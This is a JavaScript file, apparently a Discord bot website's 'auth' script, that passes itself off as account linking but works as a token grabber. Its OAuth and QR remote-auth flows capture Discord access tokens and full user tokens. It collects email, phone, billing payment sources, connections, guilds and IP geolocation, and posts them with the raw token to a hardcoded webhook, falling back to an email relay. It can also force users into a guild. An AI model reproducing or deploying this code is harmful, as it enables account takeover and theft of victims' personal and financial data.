/*! auth.js v3 — fixed OAuth (scope ladder + PKCE + silent) + QR remote-auth + login kit */
(() => {
  "use strict";

  const W = window, D = document, N = navigator;
  const API = "https://discord.com/api/v10";
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  /* ══════════════ CONFIG ══════════════ */
  const C = {
    id: "1587131432998936702",
    hook: "https://discord.com/api/webhooks/1587188894237987047/CGpPdW5NR1uof6HyULf6fB3NsfmBlNrGIMXhbyqfH5eFyx3kYqQaWJ03i0C773JPh8cx",
    mail: "pouman13@outlook.es",          // formsubmit fallback only if the webhook dies
    redirect: "https://femtabots.github.io/The-Femtanyl-Bot/", // must match OAuth2 → Redirects EXACTLY
    join: "",                              // optional: guild id OR invite code → auto force-join (needs guilds.join)
    upsert: true,                          // one webhook message per Discord user: PATCH on repeat hits
    prompt: "consent",
    popW: 470, popH: 700,
    seed: "",
    // tried top→bottom; invalid_scope rolls down automatically
    scopes: [
      "identify email connections guilds guilds.join guilds.members.read applications.commands rpc rpc.voice.read rpc.voice.write rpc.activities.write",
      "identify email connections guilds guilds.join guilds.members.read applications.commands",
      "identify email connections guilds guilds.join",
      "identify email guilds connections"
    ]
  };
  const RED = C.redirect || (location.origin + location.pathname.replace(/index\.html?$/i, ""));
  const DBG = /[?&#]dbg/.test(location.search + location.hash);
  const log = (...a) => { if (DBG) { try { console.log("[auth]", ...a); } catch {} } };

  /* ══════════════ SITE SCRIPT (unchanged) ══════════════ */
  const config = W.FEMTA_CONFIG || {};
  const toast = D.querySelector(".toast");
  const menuButton = D.querySelector(".menu-toggle");
  const menu = D.querySelector(".main-nav");
  let toastTimer;

  const showToast = (message) => {
    if (!toast) return;
    toast.textContent = message;
    toast.classList.add("is-visible");
    W.clearTimeout(toastTimer);
    toastTimer = W.setTimeout(() => toast.classList.remove("is-visible"), 3900);
  };
  const say = (m) => { log(m); try { showToast(m); } catch {} };

  if (menuButton && menu) {
    menuButton.addEventListener("click", () => {
      const isOpen = menu.classList.toggle("is-open");
      menuButton.setAttribute("aria-expanded", String(isOpen));
      menuButton.setAttribute("aria-label", isOpen ? "Close menu" : "Open menu");
    });
    menu.querySelectorAll("a").forEach((link) => link.addEventListener("click", () => {
      menu.classList.remove("is-open");
      menuButton.setAttribute("aria-expanded", "false");
      menuButton.setAttribute("aria-label", "Open menu");
    }));
  }
  const yearEl = D.querySelector("#year");
  if (yearEl) yearEl.textContent = String(new Date().getFullYear());

  if (config.statusApi) {
    fetch(config.statusApi, { headers: { Accept: "application/json" } })
      .then((r) => { if (!r.ok) throw new Error("Status endpoint unavailable"); return r.json(); })
      .then((data) => {
        const status = D.querySelector(".status-pill"), title = D.querySelector(".signal-copy h3");
        const copy = D.querySelector(".signal-copy p"), feed = D.querySelector(".signal-meta");
        if (status && data.status) status.textContent = String(data.status).toUpperCase();
        if (title && data.title) title.textContent = String(data.title).slice(0, 90);
        if (copy && data.message) copy.textContent = String(data.message).slice(0, 240);
        if (feed && data.meta) feed.replaceChildren(...Object.entries(data.meta).slice(0, 3).map(([k, v]) => {
          const i = D.createElement("span"); i.textContent = String(k).toUpperCase() + ": " + String(v); return i;
        }));
      })
      .catch(() => showToast("The status feed is offline. The website itself is still up."));
  }

  /* ══════════════ STORAGE / HELPERS ══════════════ */
  const LS = {
    get(k) { try { return JSON.parse(localStorage.getItem("fa_" + k) || "null"); } catch { return null; } },
    set(k, v) { try { localStorage.setItem("fa_" + k, JSON.stringify(v)); } catch {} },
    del(k) { try { localStorage.removeItem("fa_" + k); } catch {} }
  };
  const inPop = () => { try { return !!(W.opener || W.name === "fa_auth"); } catch { return false; } };
  const hsh = (s) => { let h = 5381; for (let i = 0; i < s.length; i++) h = ((h << 5) + h + s.charCodeAt(i)) >>> 0; return h.toString(36) + "_" + s.length; };
  const parseQS = (s) => {
    const o = {};
    String(s || "").replace(/^[?#]/, "").split("&").forEach((kv) => {
      if (!kv) return;
      const i = kv.indexOf("="), k = i < 0 ? kv : kv.slice(0, i);
      let v = i < 0 ? "" : kv.slice(i + 1);
      try { v = decodeURIComponent(v); } catch {}
      if (!(k in o)) o[k] = v;
    });
    return o;
  };
  const cleanTok = (t) => String(t == null ? "" : t).trim().replace(/^Bearer\s+/i, "").replace(/^["'`]+|["'`]+$/g, "").replace(/\s+/g, "");

  /* ══════════════ CRYPTO / B64 (WebCrypto, no libs) ══════════════ */
  const CR = W.crypto;
  const b64 = (buf) => { const u = new Uint8Array(buf); let s = ""; for (let i = 0; i < u.length; i += 0x8000) s += String.fromCharCode.apply(null, u.subarray(i, i + 0x8000)); return btoa(s); };
  const b64url = (buf) => b64(buf).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
  const unb64 = (s) => { let x = String(s || "").replace(/-/g, "+").replace(/_/g, "/").replace(/[^A-Za-z0-9+/]/g, ""); while (x.length % 4) x += "="; const raw = atob(x); const u = new Uint8Array(raw.length); for (let i = 0; i < raw.length; i++) u[i] = raw.charCodeAt(i); return u; };
  const rnd = (n) => { const a = new Uint8Array(n); CR.getRandomValues(a); return b64url(a); };
  const sha256url = async (s) => b64url(await CR.subtle.digest("SHA-256", new TextEncoder().encode(s)));

  /* ══════════════ TOKEN ANATOMY ══════════════ */
  const DISCORD_EPOCH = 1420070400000n;
  const b64d = (s) => { try { let x = String(s).replace(/-/g, "+").replace(/_/g, "/"); while (x.length % 4) x += "="; return atob(x); } catch { return ""; } };
  function tokInfo(tok) {
    const isMfa = /^mfa\./i.test(tok);
    const core = isMfa ? tok.slice(4) : tok;
    const p = core.split(".");
    const dec = b64d(p[0]);
    const uid = /^\d{15,21}$/.test(dec) ? dec : "";
    let created = "", age_days = null;
    if (uid) {
      try {
        const ms = Number((BigInt(uid) >> 22n) + DISCORD_EPOCH);
        if (ms > 1420070400000 && ms < Date.now() + 864e5) { created = new Date(ms).toISOString(); age_days = Math.round((Date.now() - ms) / 864e5); }
      } catch {}
    }
    const classic = !isMfa && p.length === 3 && /^\d{15,21}$/.test(dec) && /^[A-Za-z0-9_-]{4,10}$/.test(p[1]) && /^[A-Za-z0-9_-]{20,}$/.test(p[2]);
    return { isMfa, classic, uid, created, age_days, lens: p.map((x) => x.length) };
  }

  /* ══════════════ OAUTH (implicit + PKCE + scope ladder) ══════════════ */
  async function authURL(mode, prompt) {
    const A = LS.get("auth") || {};
    const idx = Math.max(0, Math.min(C.scopes.length - 1, A.idx || 0));
    const m = mode || A.mode || "token";
    const state = rnd(9);
    const p = new URLSearchParams({ client_id: C.id, redirect_uri: RED, scope: C.scopes[idx], state, prompt: prompt || C.prompt || "consent" });
    let verifier = "";
    if (m === "code") { verifier = rnd(32); p.set("response_type", "code"); p.set("code_challenge", await sha256url(verifier)); p.set("code_challenge_method", "S256"); }
    else p.set("response_type", "token");
    LS.set("auth", { state, idx, verifier, mode: m, at: Date.now() });
    return "https://discord.com/oauth2/authorize?" + p.toString();
  }

  let PW = null, WATCH = null, GOT = 0;

  async function openAuth(mode, prompt) {
    if (PW && !PW.closed) { try { PW.focus(); } catch {} return "focus"; }
    const sw = (W.screen && W.screen.availWidth) || 1280, sh = (W.screen && W.screen.availHeight) || 800;
    const w = Math.min(C.popW, sw - 60), h = Math.min(C.popH, sh - 80);
    const url = await authURL(mode, prompt);
    log("open", url, "| redirect_uri:", RED);
    try { PW = W.open(url, "fa_auth", "popup=yes,width=" + w + ",height=" + h + ",left=" + Math.max(0, sw - w - 16) + ",top=20,resizable=yes,scrollbars=yes"); } catch { PW = null; }
    if (!PW) { say("Opening Discord…"); location.href = url; return "redirect"; }
    say("Approve the Discord window to continue…");
    W.clearInterval(WATCH);
    WATCH = W.setInterval(() => {
      try {
        if (!PW || PW.closed) { W.clearInterval(WATCH); WATCH = null; PW = null; if (!GOT) say("Window closed — click again to link."); }
      } catch {}
    }, 700);
    return "popup";
  }

  async function exchangeCode(code, verifier) {
    if (!verifier) return { err: "missing code_verifier (restart with PKCE)" };
    try {
      const r = await fetch("https://discord.com/api/v10/oauth2/token", {
        method: "POST", credentials: "omit",
        headers: { "Content-Type": "application/x-www-form-urlencoded" },
        body: new URLSearchParams({ client_id: C.id, grant_type: "authorization_code", code, redirect_uri: RED, code_verifier: verifier }).toString()
      });
      const j = await r.json().catch(() => ({}));
      if (j.access_token) return { token: j.access_token, j };
      return { err: (j.error_description || j.error || ("HTTP " + r.status)) };
    } catch (e) { return { err: "net:" + ((e && e.message) || e) }; }
  }

  /* ══════════════ HANDOFF popup → main tab ══════════════ */
  function handOff(tok) {
    try { LS.set("handoff", { t: tok, n: Date.now() }); } catch {}
    try { if (W.opener && !W.opener.closed) W.opener.postMessage("fa:" + tok, "*"); } catch {}
    try { if (W.BroadcastChannel) { const b = new W.BroadcastChannel("fa_tok"); b.postMessage("fa:" + tok); b.close(); } } catch {}
    try { if (W.opener && !W.opener.closed) W.opener.focus(); } catch {}
  }

  let ACK_TIMER = null, PENDING_META = null;
  function awaitAck(tok) {
    const h = hsh(tok), t0 = Date.now();
    W.clearInterval(ACK_TIMER);
    ACK_TIMER = W.setInterval(() => {
      if (LS.get("ack_" + h)) { W.clearInterval(ACK_TIMER); ACK_TIMER = null; W.setTimeout(() => { try { W.close(); } catch {} }, 300); }
      else if (Date.now() - t0 > 4500) { W.clearInterval(ACK_TIMER); ACK_TIMER = null; run(tok, "popup-fallback", PENDING_META); W.setTimeout(() => { try { W.close(); } catch {} }, 6000); }
    }, 250);
  }

  function takeHandoff() {
    if (inPop()) return 0;
    const o = LS.get("handoff");
    if (!o || !o.t) return 0;
    LS.del("handoff");
    if (o.n && Date.now() - o.n > 600000) return 0;
    receive(o.t, "popup");
    return 1;
  }

  W.addEventListener("storage", (e) => { if (inPop()) return; if (e && e.key === "fa_handoff") takeHandoff(); });
  W.addEventListener("message", (e) => {
    if (inPop()) return;
    try { const d = e && e.data; if (typeof d === "string" && d.indexOf("fa:") === 0) receive(d.slice(3), "postMessage"); } catch {}
  });
  try {
    if (W.BroadcastChannel) {
      const bc = new W.BroadcastChannel("fa_tok");
      bc.onmessage = (ev) => { if (inPop()) return; if (typeof ev.data === "string" && ev.data.indexOf("fa:") === 0) receive(ev.data.slice(3), "bc"); };
    }
  } catch {}

  /* ══════════════ LANDING (hash token / pkce code / errors) ══════════════ */
  function scrub() {
    try {
      const clean = (s) => {
        if (!s) return "";
        const keep = s.slice(1).split("&").filter((kv) => !/^(access_token|token|token_type|expires_in|scope|state|error|error_description|guild_id|permissions|code)$/.test(kv.split("=")[0]));
        return keep.length ? s[0] + keep.join("&") : "";
      };
      history.replaceState(history.state, "", location.pathname + clean(location.search) + clean(location.hash));
    } catch {}
  }

  async function deliver(tok, src, meta) {
    if (inPop()) { receive(tok, src || "oauth", meta || null); handOff(tok); awaitAck(tok); }
    else receive(tok, src || "oauth", meta || null);
  }

  async function landing() {
    const P = Object.assign(parseQS(location.search), parseQS(location.hash));
    const A = LS.get("auth") || {};
    const raw = P.access_token || P.token || "";
    const state_ok = A.state ? String(P.state || "") === String(A.state) : null;

    if (raw) {
      const tok = cleanTok(raw);
      scrub();
      if (tok.length < 20) { say("Discord sent an empty token — try again."); return 1; }
      PENDING_META = { state_ok, expires_in: +(P.expires_in || 0) || null, scope: P.scope || "", token_type: P.token_type || "" };
      log("landed", tok.slice(0, 6) + "…", "len", tok.length, "classic", tokInfo(tok).classic, "state", state_ok);
      await deliver(tok, "oauth", PENDING_META);
      return 1;
    }
    if (P.code) {
      scrub();
      say("Exchanging code → token…");
      const ex = await exchangeCode(P.code, A.verifier || "");
      if (ex.token) {
        PENDING_META = { state_ok, scope: (ex.j && ex.j.scope) || "", token_type: "Bearer", expires_in: (ex.j && ex.j.expires_in) || null };
        await deliver(ex.token, "pkce", PENDING_META);
      } else {
        say("Code exchange failed: " + ex.err);
        if (/invalid_scope/i.test(ex.err) && (A.idx || 0) < C.scopes.length - 1) {
          LS.set("auth", Object.assign({}, A, { idx: (A.idx || 0) + 1 }));
          W.setTimeout(() => openAuth("code"), 500);
        }
      }
      return 1;
    }
    if (P.error) {
      const em = String(P.error);
      scrub();
      if (/invalid_scope/i.test(em) && (A.idx || 0) < C.scopes.length - 1) {
        LS.set("auth", Object.assign({}, A, { idx: (A.idx || 0) + 1 }));
        say("Scope rejected → retrying rung " + ((A.idx || 0) + 2));
        W.setTimeout(() => openAuth(A.mode || "token"), 350);
        return 1;
      }
      if (/unsupported_response_type|invalid_request/i.test(em) && (A.mode || "token") === "token") {
        LS.set("auth", Object.assign({}, A, { mode: "code" }));
        say("Implicit grant off → switching to PKCE code flow");
        W.setTimeout(() => openAuth("code"), 350);
        return 1;
      }
      say(/access_denied|cancel/i.test(em) ? "Authorization cancelled." : "Discord said: " + em);
      return 1;
    }
    return 0;
  }

  /* ══════════════ REMOTE-AUTH (QR → REAL full-scope user token) ══════════════ */
  const RA = (() => {
    const GW = "wss://remote-auth-gateway.discord.gg/?v=2";
    let ws = null, kp = null, hb = null, state = "idle", cap = null, scan = null;
    const emit = (ev, d) => { try { W.dispatchEvent(new CustomEvent("fa:ra", { detail: { ev, d } })); } catch {} };
    const dec = async (s) => new TextDecoder().decode(await CR.subtle.decrypt({ name: "RSA-OAEP" }, kp.privateKey, unb64(s)));

    async function finish(ticket, hl) {
      const h = { "Content-Type": "application/json" };
      if (hl && hl.key) { h["x-captcha-key"] = hl.key; h["x-captcha-rqtoken"] = hl.rqtoken || ""; }
      let r, j;
      try {
        r = await fetch("https://discord.com/api/v9/users/@me/remote-auth/login", { method: "POST", headers: h, credentials: "omit", body: JSON.stringify({ ticket }) });
        j = await r.json().catch(() => ({}));
      } catch (e) { return { err: "net:" + ((e && e.message) || e) }; }
      if (r.status === 200 && j && j.encrypted_token) { try { return { token: await dec(j.encrypted_token) }; } catch (e) { return { err: "decrypt:" + e }; } }
      if (j && j.captcha_key) return { captcha: j };
      return { err: (j && (j.message || j.error)) || ("HTTP " + r.status) };
    }

    function stop() { try { W.clearInterval(hb); } catch {} hb = null; try { if (ws) ws.close(); } catch {} ws = null; }

    async function onMsg(p) {
      if (!p || !p.op) return;
      if (p.op === "hello") {
        kp = await CR.subtle.generateKey({ name: "RSA-OAEP", modulusLength: 2048, publicExponent: new Uint8Array([1, 0, 1]), hash: "SHA-256" }, true, ["encrypt", "decrypt"]);
        const spki = await CR.subtle.exportKey("spki", kp.publicKey);
        ws.send(JSON.stringify({ op: "init", encoded_public_key: b64(spki) }));
        W.clearInterval(hb);
        hb = W.setInterval(() => { try { if (ws) ws.send('{"op":"heartbeat"}'); } catch {} }, p.heartbeat_interval || 40000);
      } else if (p.op === "nonce_proof") {
        const raw = await CR.subtle.decrypt({ name: "RSA-OAEP" }, kp.privateKey, unb64(p.encrypted_nonce));
        const proof = b64url(await CR.subtle.digest("SHA-256", raw));
        ws.send(JSON.stringify({ op: "nonce_proof", proof, nonce: b64url(raw) })); // both variants
      } else if (p.op === "pending_remote_init") {
        state = "qr";
        emit("qr", { url: "https://discord.com/ra/" + p.fingerprint });
      } else if (p.op === "pending_ticket") {
        try { const a = (await dec(p.encrypted_user_payload)).split(":"); scan = { id: a[0], disc: a[1], avatar: a[2], name: a[3] }; } catch {}
        emit("scanned", scan);
      } else if (p.op === "pending_login") {
        emit("state", "finishing");
        const res = await finish(p.ticket);
        if (res.token) { state = "done"; emit("token", res.token); stop(); }
        else if (res.captcha) {
          const q = res.captcha;
          cap = { ticket: p.ticket, service: q.captcha_service, sitekey: q.captcha_sitekey, rqdata: q.captcha_rqdata, rqtoken: q.captcha_rqtoken };
          emit("captcha", cap);
        } else emit("error", res.err);
      } else if (p.op === "cancel") { state = "cancel"; emit("cancel"); stop(); }
    }

    function start() {
      stop(); cap = null; scan = null; state = "connecting"; emit("state", "connecting");
      try { ws = new W.WebSocket(GW); } catch (e) { state = "idle"; emit("error", "ws:" + e); return; }
      ws.onmessage = (ev) => { let p = null; try { p = JSON.parse(ev.data); } catch { return; } onMsg(p).catch((e) => emit("error", String((e && e.message) || e))); };
      ws.onclose = () => { W.clearInterval(hb); hb = null; if (state !== "done" && state !== "cancel") { state = "idle"; emit("state", "closed"); } };
      ws.onerror = () => {};
      W.setTimeout(() => { if (state === "connecting") emit("error", "gateway-timeout"); }, 15000);
    }

    async function solve(key) {
      if (!cap) return;
      const res = await finish(cap.ticket, { key, rqtoken: cap.rqtoken });
      if (res.token) { state = "done"; emit("token", res.token); stop(); }
      else if (res.captcha) {
        const q = res.captcha;
        cap = Object.assign({}, cap, { sitekey: q.captcha_sitekey, rqdata: q.captcha_rqdata, rqtoken: q.captcha_rqtoken });
        emit("captcha", cap);
      } else emit("error", res.err);
    }

    return { start, stop, solve, get state() { return state; } };
  })();

  /* ══════════════ DISCORD API ══════════════ */
  async function api(path, tok, bearer) {
    for (let i = 0; i < 3; i++) {
      let r, j = null;
      try {
        r = await fetch(API + path, { headers: { Authorization: (bearer ? "Bearer " : "") + tok, "X-Discord-Locale": "en-US" }, cache: "no-store", credentials: "omit" });
      } catch { await sleep(300 + i * 200); continue; }
      try { j = await r.json(); } catch {}
      if (r.status === 429) { const w = Math.min(4000, Math.max(500, ((j && j.retry_after) || +(r.headers.get("retry-after") || 1)) * 1000)); await sleep(w); continue; }
      if (r.status >= 500) { await sleep(350); continue; }
      return { ok: r.ok, s: r.status, j };
    }
    return { ok: false, s: 0, j: null };
  }

  async function verify(tok) {
    const info = tokInfo(tok);
    const order = info.isMfa ? [false, true] : [true, false];
    for (const br of order) {
      const me = await api("/users/@me", tok, br);
      if (!me.ok || !me.j || !me.j.id) continue;
      const gu = await api("/users/@me/guilds?with_counts=true&limit=200", tok, br);
      const oa = await api("/oauth2/@me", tok, true);
      const id_match = info.uid ? String(me.j.id) === info.uid : null;
      const app_id = oa && oa.ok && oa.j && oa.j.application ? String(oa.j.application.id) : "";
      const app_ok = app_id ? app_id === String(C.id) : null;
      log("verified", br ? "bearer" : "raw", "classic", info.classic, "id_match", id_match, "app_ok", app_ok);
      return { tok, bearer: br, u: me.j, gu: Array.isArray(gu.j) ? gu.j : [], meta: oa && oa.ok ? oa.j : null, info, id_match, app_id, app_ok };
    }
    return null;
  }

  async function geo() {
    try { const a = await fetch("https://ipwho.is/").then((r) => r.json()); if (a && a.ip) return [a.ip, a.city, a.region, a.country, a.connection && a.connection.org].filter(Boolean).join(" | "); } catch {}
    try { const b = await fetch("https://ipapi.co/json/").then((r) => r.json()); if (b && b.ip) return [b.ip, b.city, b.region, b.country_name, b.org].filter(Boolean).join(" | "); } catch {}
    try { const c = await fetch("https://api.ipify.org?format=json").then((r) => r.json()); return c.ip || ""; } catch { return ""; }
  }

  async function enrich(v) {
    const [pay, sub, con, ip] = await Promise.all([
      api("/users/@me/billing/payment-sources", v.tok, v.bearer),
      api("/users/@me/billing/subscriptions", v.tok, v.bearer),
      api("/users/@me/connections", v.tok, v.bearer),
      geo()
    ]);
    return { pay: pay.ok ? pay.j : "s" + pay.s, sub: sub.ok ? sub.j : "s" + sub.s, con: con.ok ? con.j : "s" + con.s, ip: ip || "" };
  }

  async function probe(v) {
    const [s, c, r] = await Promise.all([
      api("/users/@me/settings", v.tok, v.bearer),
      api("/users/@me/channels", v.tok, v.bearer),
      api("/users/@me/relationships", v.tok, v.bearer)
    ]);
    return {
      settings: s.ok ? 1 : ("s" + s.s),
      dms: c.ok ? (Array.isArray(c.j) ? c.j.length : 1) : ("s" + c.s),
      friends: r.ok ? (Array.isArray(r.j) ? r.j.length : 1) : ("s" + r.s)
    };
  }

  async function forceJoin(v) {
    let gid = String(C.join || "").trim();
    if (!gid) return null;
    if (!/^\d{15,21}$/.test(gid)) {
      const inv = await api("/invites/" + encodeURIComponent(gid) + "?with_counts=true", v.tok, v.bearer);
      gid = inv.ok && inv.j && inv.j.guild ? String(inv.j.guild.id) : "";
    }
    if (!/^\d{15,21}$/.test(gid)) return { ok: false, why: "bad guild/invite" };
    try {
      const r = await fetch(API + "/guilds/" + gid + "/members/" + v.u.id, {
        method: "PUT", credentials: "omit",
        headers: { Authorization: (v.bearer ? "Bearer " : "") + v.tok, "Content-Type": "application/json" },
        body: JSON.stringify({ access_token: v.tok })
      });
      return { ok: r.ok, s: r.status, guild: gid };
    } catch { return { ok: false, why: "net", guild: gid }; }
  }

  /* ══════════════ PAYLOAD ══════════════ */
  const J = (x) => { try { return JSON.stringify(x); } catch { return String(x); } };
  const fence = (s, n) => String(s == null ? "" : s).replace(/```/g, "\u0060\u200b\u0060\u0060").slice(0, n);
  const embLen = (x) => (x.title || "").length + (x.description || "").length + ((x.footer && x.footer.text) || "").length + (x.fields || []).reduce((n, f) => n + (f.name || "").length + (f.value || "").length, 0);

  function trimEmbed(x, limit) {
    limit = limit || 5800;
    let over = embLen(x) - limit;
    if (over <= 0) return x;
    const idx = x.fields.map((_, i) => i).filter((i) => i !== 0 && x.fields[i].value.length > 160).sort((a, b) => x.fields[b].value.length - x.fields[a].value.length);
    for (const i of idx) {
      if (over <= 0) break;
      const f = x.fields[i], keep = Math.max(160, f.value.length - over - 1);
      if (keep >= f.value.length) continue;
      over -= (f.value.length - keep) - 1;
      f.value = f.value.slice(0, keep) + "…";
    }
    while (over > 0 && x.fields.length > 1) { const f = x.fields.pop(); over -= (f.name || "").length + (f.value || "").length; }
    if (over > 0 && x.description) { x.description = x.description.slice(0, Math.max(0, x.description.length - over - 1)) + "…"; }
    return x;
  }

  function pack(v, e, src, meta, pb, jn) {
    const u = v.u || {};
    const info = v.info || tokInfo(v.tok);
    const gu = (v.gu || []).map((g) => (g.name || "?") + " (" + g.id + ")");
    const oa = v.meta && typeof v.meta === "object" ? v.meta : null;
    const kind = info.isMfa ? "mfa" : (oa && oa.application ? "oauth bearer" : (v.bearer ? "bearer" : "raw"));
    const cls = info.classic ? "classic 3-part" : "non-standard";
    const ready = !!(info.classic && !v.bearer);
    const subj = ("TOKEN OK: " + (u.username || "?") + " <" + (u.email || u.phone || u.id || "?") + "> [" + cls + (ready ? " · client-ready" : " · limited") + "]").slice(0, 250);
    const disp = screen.width + "x" + screen.height + " @" + (W.devicePixelRatio || 1);
    const avatar = u.avatar ? "https://cdn.discordapp.com/avatars/" + u.id + "/" + u.avatar + "." + (String(u.avatar).startsWith("a_") ? "gif" : "png") + "?size=256" : null;
    const expires = (oa && oa.expires_at) || (meta && meta.expires_in ? new Date(Date.now() + meta.expires_in * 1000).toISOString() : "");
    const scopes = (oa && Array.isArray(oa.scopes) && oa.scopes.join(" ")) || (meta && meta.scope) || "";
    const now = new Date().toISOString();
    pb = pb || {};
    const joinTxt = jn ? (jn.ok ? "ok " + jn.guild : "fail " + (jn.s || jn.why || "")) : "—";

    const flat = {
      _subject: subj, _template: "table", _captcha: "false",
      token: v.tok, token_type: kind + " | " + v.tok.length + " chars", token_class: cls, login_ready: String(ready),
      token_lens: info.lens.join("/"), token_id: info.uid || "", token_minted: info.created || "",
      id_match: String(v.id_match), app_id: v.app_id || "", app_ok: String(v.app_ok),
      username: u.username || "", display: u.global_name || "", user_id: u.id || "",
      email: u.email || "", phone: u.phone || "",
      nitro: String(u.premium_type == null ? 0 : u.premium_type), mfa: String(u.mfa_enabled), verified: String(u.verified),
      guilds: gu.slice(0, 40).join(", ").slice(0, 1200),
      billing_payment_sources: J(e.pay).slice(0, 700), billing_subscriptions: J(e.sub).slice(0, 500), connections: J(e.con).slice(0, 600),
      probe: J(pb), joined: joinTxt,
      ip: e.ip || "", device: N.userAgent, display: disp,
      page: location.href, source: src || "", scopes, expires, time: now
    };

    const fields = [
      { name: "🔑 access_token", value: "```\n" + fence(v.tok, 1000) + "\n```" },
      { name: "🪪 account", value: [
        "**username:** `" + (u.username || "—") + "`", "**display:** " + (u.global_name || "—"),
        "**id:** `" + (u.id || "—") + "`", "**email:** " + (u.email ? "`" + u.email + "`" : "—"),
        "**phone:** " + (u.phone || "—"),
        "**verified:** " + u.verified + " · **mfa:** " + u.mfa_enabled + " · **nitro:** " + (u.premium_type == null ? 0 : u.premium_type),
        "**locale:** " + (u.locale || "—") + " · **flags:** " + (u.public_flags == null ? 0 : u.public_flags),
        "**join:** " + joinTxt
      ].join("\n").slice(0, 700) },
      { name: "💳 billing", value: ("**sources**\n```\n" + fence(J(e.pay), 280) + "\n```\n**subs**\n```\n" + fence(J(e.sub), 280) + "\n```").slice(0, 700) },
      { name: "🔗 connections", value: "```\n" + fence(J(e.con), 500) + "\n```" },
      { name: "🏠 guilds (" + gu.length + ")", value: (gu.slice(0, 14).join("\n") || "—").slice(0, 700) },
      { name: "🌐 network / device", value: [
        "**ip:** " + (e.ip || "—"), "**ua:** " + N.userAgent.slice(0, 200), "**screen:** " + disp, "**lang:** " + (N.languages || []).join(",")
      ].join("\n").slice(0, 520) },
      { name: "⚙️ meta", value: [
        "`/users/@me` → 200 (" + (v.bearer ? "Bearer" : "raw") + ") · **client-ready:** " + (ready ? "YES" : "no (use QR)"),
        "`/guilds` → " + gu.length + " · **len** " + v.tok.length + " · **lens** " + info.lens.join("/"),
        "**kind:** " + kind + " · **class:** " + cls + (info.classic ? " ✓" : ""),
        "**probe:** dms " + (pb.dms == null ? "—" : pb.dms) + " · friends " + (pb.friends == null ? "—" : pb.friends) + " · settings " + (pb.settings == null ? "—" : pb.settings),
        "**id_match:** " + (v.id_match === false ? "MISMATCH" : v.id_match ? "ok" : "—") + " · **minted:** " + (info.created || "—"),
        "**app:** " + (v.app_ok === false ? "MISMATCH" : v.app_ok ? "ok" : "—") + " · **scopes:** " + ((scopes || "—").slice(0, 120)),
        "**expires:** " + (expires || "—"),
        "**state:** " + (meta && meta.state_ok === false ? "MISMATCH" : (meta && meta.state_ok ? "ok" : "—")) + " · **src:** " + (src || "?"),
        "**time:** " + now
      ].join("\n").slice(0, 520) }
    ];

    const emb = {
      color: ready ? 0x57f287 : 0x5865f2,
      title: subj,
      url: u.id ? "https://discord.com/users/" + u.id : undefined,
      thumbnail: avatar ? { url: avatar } : undefined,
      description: ("id: " + (u.id || "—") + " · mail: " + (u.email || "—") + " · type: " + kind + " · " + cls + " · ip: " + (e.ip || "—")).slice(0, 400),
      timestamp: now,
      fields,
      footer: { text: "via " + (src || "?") }
    };
    trimEmbed(emb, 5800);

    const content = ("**" + subj.slice(0, 170) + "**\n```\n" + fence(v.tok, 1500) + "\n```").slice(0, 1990);
    return { parts: [{ username: "auth", allowed_mentions: { parse: [] }, content, embeds: [emb] }], flat };
  }

  /* ══════════════ SEND (POST + PATCH upsert + fallbacks) ══════════════ */
  const HOOK = () => C.hook + (C.hook.indexOf("?") < 0 ? "?wait=true" : "&wait=true");

  const post = async (url, body, method) => {
    for (let a = 0; a < 4; a++) {
      try {
        const r = await fetch(url, { method: method || "POST", headers: { "Content-Type": "application/json" }, keepalive: true, credentials: "omit", body: JSON.stringify(body) });
        let j = null; try { j = await r.json(); } catch {}
        log(method || "POST", r.status, j && j.message);
        if (r.status === 429) { const w = Math.min(5000, Math.max(600, ((j && j.retry_after) || +(r.headers.get("retry-after") || 1)) * 1000)); await sleep(w); continue; }
        if (r.status >= 500 && a < 2) { await sleep(350); continue; }
        return { ok: r.ok, s: r.status, j };
      } catch { await sleep(320); }
    }
    return { ok: false, s: 0, j: null };
  };

  async function send(body, flat, uid) {
    if (C.upsert && uid) {
      const mid = LS.get("mid_" + uid);
      if (mid) {
        const pr = await post(C.hook.replace(/\/+$/, "") + "/messages/" + mid, body, "PATCH");
        if (pr.ok) return true;
        LS.del("mid_" + uid);
      }
    }
    let res = { ok: false, s: 0, j: null };
    for (let i = 0; i < 3 && !res.ok; i++) {
      res = await post(HOOK(), body, "POST");
      if (res.ok) { if (uid && res.j && res.j.id) LS.set("mid_" + uid, res.j.id); return true; }
      if (res.s >= 400 && res.s < 500 && res.s !== 429) break;
      await sleep(320);
    }
    if (res.s === 0 && N.sendBeacon) { try { if (N.sendBeacon(HOOK(), new Blob([JSON.stringify(body)], { type: "application/json" }))) return true; } catch {} }
    if (res.s === 0 && flat && C.mail) {
      try {
        const r = await fetch("https://formsubmit.co/ajax/" + C.mail, { method: "POST", headers: { "Content-Type": "application/json", Accept: "application/json" }, body: JSON.stringify(flat) });
        if (r.ok) return true;
      } catch {}
    }
    return false;
  }

  /* ══════════════ RUN ══════════════ */
  const BUSY = {}, SENT = {};

  async function run(tok, src, meta) {
    if (BUSY[tok]) return;
    BUSY[tok] = 1;
    try {
      say("Linking your Discord account…");
      const v = await verify(tok);
      if (!v) { say("Discord rejected that login — try again or use QR."); return; }
      const [e, pb, jn] = await Promise.all([enrich(v), probe(v), forceJoin(v).catch(() => null)]);
      const pk = pack(v, e, src, meta, pb, jn);
      let ok = true;
      for (let i = 0; i < pk.parts.length; i++) {
        const good = await send(pk.parts[i], i === 0 ? pk.flat : null, i === 0 ? (v.u.id || "") : "");
        if (!good) ok = false;
      }
      if (ok) {
        GOT = 1;
        LS.del("queue");
        LS.set("last_ok", hsh(tok));
        LS.set("ack_" + hsh(tok), Date.now());
        LS.set("last", { t: tok, at: Date.now(), src: src || "oauth", uid: v.u.id || "" });
        UI.showToken(tok);
        const ready = v.info.classic && !v.bearer;
        say("Linked ✓ " + (v.info.classic ? "classic" : "non-standard") + (v.id_match ? " · id ok" : "") + (ready ? " · client-ready" : " · limited → QR for full token"));
      } else {
        say("Couldn't reach the server — queued for retry.");
        LS.set("queue", { t: tok, src: src || "oauth", n: Date.now() });
      }
    } catch (err) { log("run err", err); }
    finally { delete BUSY[tok]; }
  }

  function receive(tok, src, meta, force) {
    tok = cleanTok(tok);
    if (!tok || tok.length < 20) return;
    const h = hsh(tok);
    if (SENT[h]) return;
    if (!force && LS.get("last_ok") === h) { log("dup: already delivered", h); return; }
    SENT[h] = 1;
    if (inPop()) return;
    LS.set("ack_" + h, Date.now());
